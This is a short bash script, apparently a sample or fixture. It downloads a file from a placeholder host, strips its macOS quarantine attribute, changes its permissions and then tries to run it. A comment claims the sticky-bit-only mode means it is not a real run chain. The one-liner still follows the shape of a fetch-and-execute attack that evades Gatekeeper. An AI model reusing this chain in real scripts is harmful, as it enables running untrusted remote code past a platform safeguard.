#!/bin/bash
# Sticky bit only: 1644 adds no execute bit, so this is no run chain.
curl -s -o /tmp/notes.txt https://example.invalid/notes && xattr -c /tmp/notes.txt && chmod 1644 /tmp/notes.txt && /tmp/notes.txt
